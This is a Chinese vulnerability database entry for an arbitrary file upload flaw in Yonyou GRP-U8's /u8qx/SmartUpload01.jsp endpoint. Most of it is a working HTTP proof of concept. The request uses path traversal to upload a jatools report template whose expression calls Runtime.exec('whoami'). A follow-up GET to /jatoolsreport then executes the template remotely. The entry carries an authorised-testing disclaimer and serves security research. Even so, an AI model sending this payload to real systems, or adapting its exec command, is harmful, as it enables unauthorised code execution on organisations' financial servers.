---
title: 用友grp u8 /u8qx/SmartUpload01.jsp 任意文件上传
cve: ''
severity: 严重
type: 文件上传
vendor: 用友
product: 用友grp u8
published: '2023-10-23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/73482524-bcd9-472c-a4cd-7f3d82e12eb5
biupoc_url: https://poc.biu.life/ti/_UHunOh5C-BMnMcjFUUHTw9vdQbWLZ5dUwPXwK4oFUUiaAcznArAfTkhV7H_jzegkCH53I0o8-KbujNNOkYg2KMR6rb0jdgyxpYw2vnI6_qOUA
references:
- https://blog.csdn.net/qq_36618918/article/details/135199281
- https://www.xway.cn/bug/vulnerability.php?id=112&page=3
- https://www.ddpoc.com/DVB-2023-5441.html
- https://www.ufida168.com/support_detail/1719.html
- https://www.ufida168.com/news/1543.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.cnblogs.com/pursue-security/p/17685037.html
---

# 用友grp u8 /u8qx/SmartUpload01.jsp 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_UHunOh5C-BMnMcjFUUHTw9vdQbWLZ5dUwPXwK4oFUUiaAcznArAfTkhV7H_jzegkCH53I0o8-KbujNNOkYg2KMR6rb0jdgyxpYw2vnI6_qOUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：用友grp u8
- **收录日期**：2023-10-23
- **PoC 状态**：Public

## 描述

用友grp u8 /u8qx/SmartUpload01.jsp 任意文件上传，攻击者可以执行代码

## PoC

```http
POST /u8qx/SmartUpload01.jsp HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----800717874476702101754515
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
Content-Length: 3438

------800717874476702101754515
Content-Disposition: form-data; name="uname"

../../../../../../../../../gogogo
------800717874476702101754515
Content-Disposition: form-data; name="input_localfile"; filename="gogogo.pdf"

<jatools Class="jatools.ReportDocument" Name="jatools report template">
<VariableContext>
</VariableContext>
<Page>
<Name>panel</Name>
<Children ItemClass="PagePanel">
<Item0>
<Name>header</Name>
<Width>753</Width>
<Height>80</Height>
<Children ItemClass="Label">
<Item0>
<Text>用一个Student对象,和其getMembers()方法,作成一个嵌套的表格dlvmwt</Text>
<ForeColor>-65536</ForeColor>
<X>41</X>
<Y>15</Y>
<Width>362</Width>
<Height>62</Height>
</Item0>
</Children>
<Type>100</Type>
</Item0>
<Item1>
<Name>footer</Name>
<Y>802</Y>
<Width>753</Width>
<Height>280</Height>
<Type>103</Type>
</Item1>
<Item2>
<Name>body</Name>
<Y>80</Y>
<Width>753</Width>
<Height>722</Height>
<Children ItemClass="Table">
<Item0>
<NodePath>学生表</NodePath>
<X>115</X>
<Y>77</Y>
<Children>
<Item0 Class="Label">
<Text>家庭成员</Text>
<Border/>
<PrintStyle>united-level:1;</PrintStyle>
<Cell>
<Row>3</Row>
<Col>0</Col>
<RowSpan>2</RowSpan>
</Cell>
</Item0>
<Item1 Class="Label">
<Text>关系</Text>
<BackColor>-4144897</BackColor>
<Border/>
<Cell>
<Row>3</Row>
<Col>1</Col>
</Cell>
</Item1>
<Item2 Class="Label">
<Text>性别</Text>
<BackColor>-4144897</BackColor>
<Border/>
<Cell>
<Row>3</Row>
<Col>2</Col>
</Cell>
</Item2>
<Item3 Class="Label">
<Text>年龄</Text>
<BackColor>-4144897</BackColor>
<Border/>
<Cell>
<Row>3</Row>
<Col>3</Col>
</Cell>
</Item3>
<Item4 Class="Label">
<Text>得分</Text>
<Border/>
<Cell>
<Row>2</Row>
<Col>0</Col>
</Cell>
</Item4>
<Item5 Class="Label">
<Text>性别</Text>
<Border/>
<Cell>
<Row>1</Row>
<Col>0</Col>
</Cell>
</Item5>
<Item6 Class="Label">
<Text>姓名</Text>
<Border/>
<Cell>
<Row>0</Row>
<Col>0</Col>
</Cell>
</Item6>
<Item7 Class="Text">
<Variable>=$学生表</Variable>
<Border/>
<Cell>
<Row>0</Row>
<Col>1</Col>
<ColSpan>3</ColSpan>
</Cell>
</Item7>
<Item8 Class="Text">
<Variable>=$学生表.value()</Variable>
<Border/>
<Cell>
<Row>1</Row>
<Col>1</Col>
<ColSpan>3</ColSpan>
</Cell>
</Item8>
<Item9 Class="Text">
<Variable>=$学生表.getName()</Variable>
<Border/>
<Cell>
<Row>2</Row>
<Col>1</Col>
<ColSpan>3</ColSpan>
</Cell>
</Item9>
<Item10 Class="RowPanel">
<Cell>
<Row>4</Row>
<Col>0</Col>
<ColSpan>4</ColSpan>
</Cell>
<Children ItemClass="Text">
<Item0> <Variable></Variable>
<Border/>
<Cell>
<Row>4</Row>
<Col>3</Col>
</Cell>
</Item0>
<Item1>
<Variable></Variable>
<Border/>
<Cell>
<Row>4</Row>
<Col>2</Col>
</Cell>
</Item1>
<Item2>
<Variable>;</Variable>
<Border/>
<Cell>
<Row>4</Row>
<Col>1</Col>
</Cell>
</Item2>
</Children>
<NodePath>成员</NodePath>
</Item10>
</Children>
<ColumnWidths>60,60,60,60</ColumnWidths>
<RowHeights>20,20,20,20,20</RowHeights>
</Item0>
</Children>
<Type>102</Type>
</Item2>
</Children>
</Page>
<NodeSource>
<Children ItemClass="ArrayNodeSource">
<Item0>
<Children ItemClass="ArrayNodeSource">
<Item0>
<TagName>成员</TagName>
<Expression>$.value()</Expression>
</Item0>
</Children>
<TagName>学生表</TagName>
<Expression>
new Object[]{
new java.util.Scanner(Runtime.getRuntime().exec("whoami").getInputStream()).useDelimiter("\\A").next()
}
</Expression>
</Item0>
</Children>
</NodeSource>
</jatools>
------800717874476702101754515--

GET /jatoolsreport?file=/gogogo.pdf&as=dhtml
```

独立文件：[`pocs/2023/2023_用友grp-u8-u8qx-smartupload01-jsp-任意文件上传.http`](../../pocs/2023/2023_用友grp-u8-u8qx-smartupload01-jsp-任意文件上传.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/73482524-bcd9-472c-a4cd-7f3d82e12eb5
- https://blog.csdn.net/qq_36618918/article/details/135199281
- https://www.xway.cn/bug/vulnerability.php?id=112&page=3
- https://www.ddpoc.com/DVB-2023-5441.html
- https://www.ufida168.com/support_detail/1719.html
- https://www.ufida168.com/news/1543.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.cnblogs.com/pursue-security/p/17685037.html
